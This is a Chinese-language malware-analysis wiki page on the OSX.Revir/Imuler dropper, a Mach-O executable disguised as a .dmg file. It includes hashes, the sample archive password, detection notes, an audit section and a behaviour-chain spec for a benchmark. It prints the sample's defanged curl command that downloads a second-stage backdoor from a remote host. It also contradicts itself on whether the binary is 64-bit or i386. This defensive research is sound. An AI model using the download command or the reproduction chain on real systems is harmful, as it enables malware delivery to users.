---
title: "[sample] macOS_Revir_FakeImageDMGDropper_b1e52289（OSX.Revir/Imuler伪装图像与DMG文档双载体诱点执行并拉取二阶段后门）"
category: 高危权限诱导
platform: macOS
family: OSX.Revir-Imuler
sha256: b1e52289977e72ef905e07cbec8a7fbb72706fd2450aadb90acaf5377c0be8ef
archive_sha256: 5516e5f4999ba75edaad4e860b9b4df1966c44101fa9d4f1b0d2e5a8046d7fc8
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\b1e52289977e72ef\\Revir.dmg"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\Revir.zip"
source_pool: ObjectiveSee_Local
attack_surface: ["macos_macho_disguised_as_dmg", "remote_stage_fetch"]
coercion_mechanisms: ["dmg_extension_double_click_lure"]
evasion_techniques: ["extension_magic_mismatch", "no_code_signature", "remote_stage_staging"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-21
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "其他社工投递"
harmony_demo_mapping: "其他社工投递：文件类型伪装双击执行（模拟『.dmg/图片文档』图标但实体为可执行 Mach-O），无权限弹窗，直接落地并远程拉取二阶段"
---
# [sample] macOS_Revir_FakeImageDMGDropper_b1e52289（OSX.Revir/Imuler伪装图像与DMG文档双载体诱点执行并拉取二阶段后门）

> **一句话画像**：Intego 与 F-Secure 追踪的经典双阶段木马 `OSX.Revir / Imuler` 实样（`Revir.dmg`，188 KB）：实为无签名 Mach-O 可执行体而非磁盘映像，伪装图像/文档图标诱导双击打开展示诱饵内容的同时，从 `tarmu[.]narod[.]ru/cdmax` 拉取二阶段后门实施文档窃密与截屏。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 主载荷 SHA-256 | `b1e52289977e72ef905e07cbec8a7fbb72706fd2450aadb90acaf5377c0be8ef` |
| 归档包 SHA-256 | `5516e5f4999ba75edaad4e860b9b4df1966c44101fa9d4f1b0d2e5a8046d7fc8` |
| 所属赛道 / 平台 / 家族 | `高危权限诱导` / `macOS` / `OSX.Revir-Imuler` |
| 样本来源池 | `ObjectiveSee_Local`（本地长期持久化样本库） |
| 样本内路径 / 体积 | `Revir/Revir.A/Revir.dmg` / `188,951` 字节 |
| 载荷形态 / 签名链 | `Mach-O Mach-O` / `无签名` (`id=N/A`) |
| 静态高敏行为命中 | `app_data_harvest, remote_stage_fetch` |
| 本地解包实体路径 | [Revir.dmg](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b1e52289977e72ef/Revir.dmg) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\b1e52289977e72ef\Revir.dmg`) |
| 本地原始加密归档包（Objective-See，密码 `infect3d`） | [Revir.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/objective_see/Revir.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\Revir.zip`) |
| 挂载主事件档案 | [[[事件] PyStealer采用临时签名将macOS窃密应用捆绑包伪装成PDF文档诱导点击越过安全警告运行案]] |

## 2. 实际攻击手法与静态逆向实证

- **扩展名与魔数错配实证**：虽命名为 `.dmg`，文件头实为原生 Mach-O 二进制并硬编码远端下载链 `hxxp://tarmu[.]narod[.]ru/cdmax`，静态魔数与后缀一致性核验即可立即识别伪装。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_fake_media_executable_lure, macos_remote_stage_dropper`
  - 诱导/胁迫机制：`fake_image_or_document_icon_double_click_lure`
  - 规避与对抗特征：`executable_disguised_with_dmg_suffix, remote_russian_host_payload_fetch`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：核验签名链真实性（区分无签名/ad-hoc 临时签名、灰产开发者 ID 签名或伪造 `com.apple.*` Bundle ID）、Mach-O/脚本高敏 API 组合（`osascript`、`dscl`、`AXIsProcessTrusted`、`AuthorizationExecuteWithPrivileges`、`TCC.db`、`Keychain`）及打包异常（`LSUIElement=True`、`Platypus`、扩展名与魔数错配）。
  - **HSDR（高敏行为识别）**：实时关联伪系统弹窗/提权进程树、Wi-Fi 代理与根证书注入、`LaunchAgents` 驻留、钥匙串/浏览器敏感路径批量读取及外传行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合弹窗文案（假系统设置、假不兼容报错、假缓存清理、假钱包更新）与调用进程真实签名主体进行跨模态核验，在保持良性系统工具误报率 `< 1%` 的同时精准截断诱导链。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 二进制内嵌明文 `curl` 远程拉取命令串，具备可提取的静态行为文本，可支撑 SG 层。
- **落盘二进制精确校验**：`SHA-256 = b1e52289977e72ef905e07cbec8a7fbb72706fd2450aadb90acaf5377c0be8ef` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b1e52289977e72ef/Revir.dmg)

**实证复核摘要**：字节核验证实 `Revir.dmg` 实为无签名 Mach-O 64 位小端可执行体（魔数 `cefaedfe`、无 UDIF koly 尾部、`fs_info` 为空），扩展名与真实格式错配成立，且二进制内嵌明文命令 `curl -o /tmp/updtdata hxxp://tarmu[.]narod[.]ru/cdmax`，远端二阶段拉取行为可直接从字节确认。但二阶段载荷并未随样本落盘，原报告关于文档窃密与截屏的能力描述超出本轮实证边界，只能作为家族背景推断保留并加限定语重写。

**本地磁盘实测证据锚点**：
- 文件头魔数 `cefaedfe07000000` 与 `unpacked_dmg.status=no_koly_trailer`、`fs_info=null` 共同证实名为 `.dmg` 的文件实为 Mach-O 64 位小端原生可执行体，而非磁盘映像。
- 二进制内嵌明文命令 `curl -o /tmp/updtdata hxxp://tarmu[.]narod[.]ru/cdmax`，运行期远程拉取行为可直接从字节核验。
- `bin_certs` 为空，样本无签名；`bin_beh` 仅此一条行为串，二阶段载荷未随样本落盘。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 称静态命中 `app_data_harvest` 与二阶段“文档窃密与截屏”，ground_truth 仅有 `curl` 下载命令一条行为串，二阶段载荷不在本地样本内，相关能力无法核验。
- 原 MD 称伪装图像/文档图标与“双载体”，ground_truth 仅证实 `.dmg` 扩展名与 Mach-O 魔数错配（无 koly 尾部、fs_info 为空），图标与诱饵内容无字节证据。
- 原 MD 未说明二阶段载荷不可见的取证边界；`archive_sha256` 在本批 ground_truth 中无对应核验项。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`其他社工投递`
- **方案 A 归属赛道**：`其他用户行为诱骗`（细分类型：`rat_loader_dropper`）
- **对应鸿蒙 PC 模拟目标**：其他社工投递：文件类型伪装双击执行（模拟『.dmg/图片文档』图标但实体为可执行 Mach-O），无权限弹窗，直接落地并远程拉取二阶段
- **界面诱骗规格（UI 复现要素）**：[实测字节] 无自绘窗口、无文案、无按钮：188,951 字节 i386 Mach-O 被命名为『Revir.dmg』并配文档图标，用户双击即由 Finder 直接执行。[同族参考] Revir/Imuler 变体亦伪装为 .jpg 图片经聊天工具传播，诱导点开。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 压缩包解出名为 Revir.dmg 的文件，诱导用户当作磁盘映像/文档双击。
- Step 2 (身份伪装/绕过): 扩展名与图标伪装为 DMG，实际为 i386 Mach-O；无代码签名（signed=false、无证书），链接 Cocoa。
- Step 3 (诱骗界面与交互): 无任何弹窗或授权请求，双击即静默执行，纯文件类型欺骗。
- Step 4 (关键系统API/命令调用): 仅导入 _system$UNIX2003，通过 system() 执行 shell 命令完成落地与拉起二阶段。
- Step 5 (窃密/持久化/外传): 向实测 URL hxxp://tarmu[.]narod[.]ru/cdmax 拉取二阶段后门并执行；持久化与窃密细节受符号表精简限制，归为同族参考。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- i386 Mach-O，LC_SYMTAB 45 个符号，仅导入 _system$UNIX2003，链接 Cocoa 框架
- code_sig signed=false，无 signing_id、无证书、无 entitlements
- urls 实测提取 hxxp://tarmu[.]narod[.]ru/cdmax
- 文件 188,951 字节，.dmg 扩展名与 Mach-O 魔数不符（类型伪装实证）

> **静态 vs 动态边界诚实声明**：类型伪装、i386 无签名与远程下载 URL 均由本地字节直接证实；pt_dossier 标注的 TCC_PERM/行为2 在静态 tcc_strings 中无对应证据（i386 老样本），故按静态实证归入纯社工投递，档案映射仅作同族参考。
<!-- HARMONYOS_REPRO_END -->
